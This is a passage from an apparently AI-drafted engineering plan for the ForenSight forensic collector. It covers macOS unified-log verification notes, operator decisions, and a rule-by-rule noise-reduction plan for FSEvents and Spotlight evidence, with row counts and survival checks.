  28 locks recoverable from the 32 Away rows** (sum of absorbed records equals 83; unpaired ones
  present as their own rows).
- Crashes: all 10 report paths present across the 5 merged rows (`record_count` sums to 10; paths list
  and overflow counter agree).
- Bluetooth: `connect_count + disconnect_count` equals the number of `ready` + `disconnected` records
  read; the device id and name survive.

**Not exercised on the real host: unverified, not "working".** The Real-Host Gate cannot confirm a
clause against data the host does not contain. Families with **zero real rows** in every run:
SSH accepted/failed/invalid, Screen Sharing, Console Login, Touch ID Rejected, Account Password
Changed/Failed, Gatekeeper Blocked, XProtect Remediator, Manual Profile, and in Lab: USB mass storage,
Network Share, Browser Safe Storage, Firewall Deny. The synthetic tests in
`tests/ForenSight.Tests/Functional/MacUnifiedLogTests.cs` cover parsing only. **Both defects in 13.2 were
in clauses written from documentation and never observed live.** Treat the unexercised families as
likely to hide a third. Recommended probe, safe and read-only on this host: for each family, list the
real message prefixes in that process/category with the same one-liner used for Bluetooth, and
compare against the collector's regexes. Seeding any of them (an SSH login, a USB stick) needs the
user's yes (it would drive the host).

### 13.8 Decisions that need the user

1. **Kernel `USBMSC` clause (P2).** 90 s, 0 rows, shape never observed. Options: (a) own concurrent
   pass with a 120 s timeout, marked unverified (recommended: keeps the gateway's USB category and
   caps its cost); (b) drop it from the unified-log tier and rely on FSEvents, which sees mounts
   (declared gap: no USB serial); (c) run it only if a probe shows `kernel` carries a USB message on
   this OS. Needs one USB-C storage plug and a look at the real message to choose between (a) and (c).
2. **Hide the constant `message` text (P6).** CLAUDE.md §4C says prune a column that is the same on
   ~99% of rows; the gateway §6 called `message` "the evidence". Recommended: omit it where it is a
   fixed template and print the template once in the footprint; keep it wherever it carries data.
3. **Concurrency cap for child `log` processes (13.4).** Recommended `min(passes, ProcessorCount / 2)`.
4. **Does the report table honour a `summary` column?** I did not audit the front-end column
   picker. If it shows every key, the union-schema problem (25% to 50% filled) needs a per-event
   column list on the report side as well.

### 13.9 Brief for the builder (Sonnet, `collector-dev`)

- Read this section, `CLAUDE.md` "Global standards" and "The Forensic Relevance Standard", and
  `docs/NOISE-REDUCTION-PLAYBOOK.md` §3 to §5.
- Build P1 first. It is behaviour-preserving: the proof is a replay in which the split-pass facts
  equal the single-pass facts for the same ndjson. Per-pass `Accumulator`, per-pass timeout and
  footprint line, pass count in the disclosure.
- Then P4 (Bluetooth), P3, P5, P6/P7, P8, one commit each, with the survival assertion in every test.
- The most important assertion is what survives (13.7). A count that went down is the easy half.
- Premise check before P3: pair on the process-local sequence only; a `Wake` without an earlier
  `Sleep` in the window stays a row. Premise check before P5: group by `application` plus gap, not by
  report path.
- Do not run the VM sweep scripts. Do not drive the user's apps to make test data.
- Real-Host Verification Gate applies to every change: run the CLI as root on this Mac and paste the
  new counts next to 13.5's projections (Live 78, Lab about 43).

## 14. macOS FSEvents + Spotlight — round six, the investigator's-chair pass (plan, 2026-11-13)

**Status: awaiting operator approval.** Opus plan, measured read-only on `/Volumes/exFAT/ForenSight-runs/2026-11-12-mac-sweep/2026-CF-1112/case.sqlite` (213,014 facts). Spotlight Store 99,315 (46.6%), FSEvents 70,178 (32.9%), everything else 43,521.

### 14.0 Findings
- **Defect B1 (fix first):** FSEvents footprint says the 2,000,000-record cap was hit and the timeline is TRUNCATED. `rawRecordsSeen++` runs before `HardExcludeRuleId`, so 1,269,055 hard-excluded records (322,648 ForenSight scratch, 142,717 `System/Library`) spend the budget, and logs are read in enumeration order — the cut user acts are arbitrary, not the oldest. Fixing it will RAISE FSEvents by the real evidence currently lost.
- FSEvents is already one row per (volume, path); 95% have `record_count` 1. Biggest buckets: `Library/Apple/System/Library/InstallerSandboxes` 29,947; atomic-write temps missed because the regex `[\w-]` excludes spaces (`.com.brave.Browser.Local State.LaTpHa` 9,434 etc.) 11,088; `CommandLineTools/SDKs` 5,239; `private/tmp` claude-cwd 2,727 / MSBuild 999; `Previous System/` 2,870; headless profiles 2,064; Electron caches 1,679; `ProtectedSystem` 537.
- Spotlight: `owner_uid` = 501 on every row that has one — no further owner signal. `~/Library/**` 50,095 rows, of which **21** carry any interaction attribute. Brave 19,460 (Greaselion/Temp 7,439, 7 BraveWallet versions × 1,427), VS Code 11,752, zoom 4,916. CoreSpotlight `com.apple.help.topic` 4,014.
- "Normal files": Document Content 3,967 → 1,153 under `/Volumes` (already fixed by the 11-13 volume rule), 1,400 machinery (755 with no entity hit). VM Disk Files 222 = 111 files × 2 rows, 208 are split extents.

### 14.1 Investigator's view
- **FSEvents** — asks: what was created/renamed/deleted, where, when; staged then wiped; sent to Trash/iCloud/Dropbox/USB. Keep user roots, Trash, cloud, `.ssh`, shell sessions, Launch*, Keychains, `/private/tmp` staging, `/var/log`, `/var/audit`, every Removed row on a user-reachable path. Remove installer/SDK/framework staging/build markers. Edge: log clearing (`var/log`/`var/audit` kept incl. Previous System); deleted traces (only F18/F19 touch user roots, real file keeps its row); removable media (external stores empty on this host — unit test required).
- **Spotlight** — asks: what was opened, how often, last when; downloaded from where; indexed but gone; calls/messages/contacts/calendar. Keep any interaction attribute, user roots, unpathed rows, executables/scripts/plists, CoreSpotlight comms. Remove app-private files with no interaction attribute. Edge: malware in `~/Library/Application Support` (executable/script/plist/dot-file keep-lists + Medium+ safety net); deleted ancestors (unpathed kept).

### 14.2 Rules (H = hard-exclude, C = classify then drop)
| # | Signal | Mech | Rows | Investigator's view |
|---|---|---|---:|---|
| F10 | Fix `AtomicWriteTempFile` target segment to any non-`/` chars | H | 11,088 | ms-lived temp copy; real file keeps its row |
| F11 | `^Library/Apple/` (SIP) | H | 30,047 | OS update writing to itself |
| F12 | `^Library/Developer/CommandLineTools/SDKs/` | H | 5,239 | stubs never executed; `usr/bin` stays |
| F13 | `^private/var/containers/Data/ProtectedSystem/` | H | 537 | SIP daemon containers |
| F14 | Chromium `-headless/scoped_dir<id>/` interior | C | 2,064 | the `scoped_dir` row stays |
| F15 | Browser component/extension version interiors, `screen_ai`, Greaselion | C | 1,413 | id/version rows + Extensions collector stay |
| F16 | `/Cache_Data/`, `/Partitions/*/Cache/` | C | 1,679 | HTTP cache; history/cookies untouched |
| F17 | `private/tmp/{MSBuild\d+, claude-<hex>-cwd, NuGetScratch/}` | C | 3,758 | fixed-shape tool markers; other /tmp stays |
| F18 | `\.tmp\.\d+\.[0-9a-f]{8,}$` | H | 731 | target file keeps its row |
| F19 | `/.gradle/` in dependency-cache fragments | H | 244 | build cache |
| F20 | Strip `Previous System/` then re-apply OS-state rules | H | 2,203 | `var/audit`, `var/log`, other tmp stay |
| | **FSEvents union** | | **59,003** | 70,178 → 11,175; 0 rows removed under Downloads/Documents/Pictures/Movies/Music/iCloud/Dropbox/Trash/.ssh |
| S10 | Spotlight: `~/Library/**`, `/Library/{Audio,Application Support}/**` AND no interaction attribute (last_opened, open_count, where_froms, tags, comment, shared, downloaded, finder_flags, ProvablyAbsent, risk_indicator); keep-lists for executables/scripts/apps/dylib/dmg/pkg/zip/plist, dot-files, carve-outs (Mobile Documents, Messages, Mail, CloudStorage, Group Containers, Containers/*/Data/{Documents,Downloads,Desktop}, MobileSync, ScreenRecordings, Scripts, Services, Fonts, Keychains, LaunchAgents, non-Apple Application Scripts, chatSessions) | C | 50,709 | interaction attributes = LaunchServices' record that a person acted (object/actor signal). Replay: 0 where-froms, 0 last-opened, 0 ProvablyAbsent removed |
| S11 | `com.apple.help.topic`, `com.apple.toolkit.tool` → `OsCatalogueContentTypes` (CoreSpotlight) | H | 4,198 | Apple Help + Shortcuts catalogue |
| | **Spotlight union** | | **54,907** | 99,315 → 44,408 |
| D1 | Document Content machinery globs | C | 1,400 (755 no hit) | PII hits stay as own facts |
| V1 | §2c merge 2 rows per VM disk; collapse `-sNNN.vmdk` extents with `extent_count` | agg | 222 → ~10 | every extent named in `extents` |

**Declined:** `.claude/worktrees|projects|sessions` (user intent); Trash interiors (deleted evidence); Dropbox `Mac/` mirror (what left the machine); ~~unpathed Spotlight 14,592~~ (now CLASSIFIED, see Decisions 2); any `owner_uid` rule (constant).

### 14.3 Aggregation
FSEvents: no further collapse (already per path). Spotlight: none. VS Code Local History (7,776 blobs) holds prior versions incl. deleted files — needs its own parser + gateway (forward pointer). VM disks: V1.

### 14.4 Before → after (this sweep)
Total 213,014 → ≈97,085. Spotlight 99,315 → 44,408. FSEvents 70,178 → 11,175 (will rise after B1). Document Content 3,967 → ≈2,059.

### 14.5 Survival set (check by name on the final sweep)
FSEvents: Downloads screenshots, iCloud Downloads PDFs, Trash `IMG_0024.MOV`/`IMG_0025.MOV`/`IMG_0001.jpg`/`ForensicLLM…html`, `.zsh_sessions`, `.claude/projects|sessions`, LaunchAgents/Daemons, Keychains, VeraCrypt support, `var/audit`+`var/log` incl. Previous System, every created-then-deleted user-root row, one `scoped_dir` per headless profile. Spotlight: 313 where-froms, 5,263 last-opened, 9 ProvablyAbsent, tags, 1,822 comments, 11 shared, calls 2,270, messages 1,134, calendar 1,147, contacts, 1,830 `~/Library` executables, 88 chatSessions, `/Applications/Screenshots/*`, ScreenRecordings. VM: `demo-vm/{win7-work.qcow2,staging.vmdk,burner.vdi}` + both `.vmwarevm`. Not exercisable here: removable-media FSEvents, malware in `~/Library` — unit tests.

### 14.6 Build steps (one commit each; builders never run the VM sweep)
B1 cap counts retained only + newest-first read + footprint names the cut end (premise: APFS enumeration order). B2 F10–F13, F18–F20 in `HardExcludeRuleId` (raw no-leading-slash paths + survival asserts). B3 F14–F17 as `noise-rules.json` (premise: glob matches without leading slash). B4 S10 predicate (`DirectoryRecordNoiseReason` pattern, real emitted field names) + S11. B5 D1. B6 V1. B7 footprint lines, MODULE-INTELLIGENCE-PASS row, re-measure §12.8a divergence.

### 14.7 Footprint lines
Per-rule counts for FSEvents OS state; cap line only when hit ("retained records only; newest-first; k oldest not read"); Spotlight `app-state-no-interaction` count with keep-lists named; CoreSpotlight catalogue count; VM extents merged count; zero-removal rules print `=0`.

### 14.8 Proposed CLAUDE.md §1c — "Reason from the investigator's chair"
Before any noise rule, state for the sub-artifact: (a) the examiner's on-scene questions; (b) rows that answer them (kept); (c) rows that never can, and why an examiner would skip them (removed); (d) the edge case where a boring row is key evidence (deleted traces, log clearing/timestomping, encrypted containers, removable media, cloud-sync of deleted files) and how the rule keeps it. A rule whose (d) is unanswered is not built. Data shape alone never justifies removal.

### Decisions (operator, 2026-11-14)
1. S10: interaction-gated scope (~50.7k) — as recommended.
2. Unpathed Spotlight 14,592: **CLASSIFY, not keep** (operator overrode the recommendation: "who's gonna see 15,000 Spotlight rows for a chance of a deleted folder"). Mechanism is C (classify then drop), gated on the same S10 no-interaction attribute set, so an unpathed row WITH an interaction attribute, or any row an analyzer scores Medium+, still survives. Remove it from the Declined list above.
3. D1: only the 755 machinery doc rows with no hit.
4. `.claude/skills/synced` (481) + `.agents/skills` (344): exclude.
5. §1c adopted into CLAUDE.md (2026-11-14).

**Implementation note, D1 (review fix, 2026-11-14).** D1 runs after the content rule, which already classifies every no-hit row with readable text (`no-signal`). So in practice D1 only ever reached the rows the content rule deliberately exempts: a password-protected body (`extraction_error`) or a ciphertext blob (`content_class`). Measured on the 12 Nov sweep, all 777 no-hit machinery rows were of that kind: 776 `BINARY / ENCRYPTED_BLOB` and 1 extraction error. They sat in `~/Library` (489), `~/Downloads/*.app/Contents` (195), `~/.vscode` (61) and similar trees. Paths like `~/.cache` and `~/Library/Logs` are suspect-writable, and an encrypted container there is exactly the §1c(d) edge case. D1 now exempts any row with `extraction_error` or `content_class`. **Its real count on that sweep falls from 777 to 0, and it is now unreachable.** Only Content Extraction rows carry the `entity_hits` marker D1 keys on, and every such row with readable text and no hit is already `no-signal`. The rule stays in place and is disclosed at zero. Deleting it is the operator's call.

### Open decisions (original wording, answered above)
1. S10 scope: interaction-gated `~/Library` + `/Library/{Audio,Application Support}` (~50.7k, recommended) vs per-vendor rules (~34k, rots).
2. Unpathed Spotlight 14,592: keep (recommended) vs classify no-interaction ones.
3. D1: all 1,400 machinery doc rows vs only the 755 with no hit.
4. `.claude/skills/synced` (481) + `.agents/skills` (344): exclude vs keep.
5. Adopt §1c into CLAUDE.md.

> **Implementation note (2026-11-14):** after the review fix exempted encrypted/password-protected bodies, D1 matched 0 rows on the 12 Nov baseline (all 777 candidates were concealment signals), and plain no-hit bodies are already `no-signal`. Operator approved deleting D1.
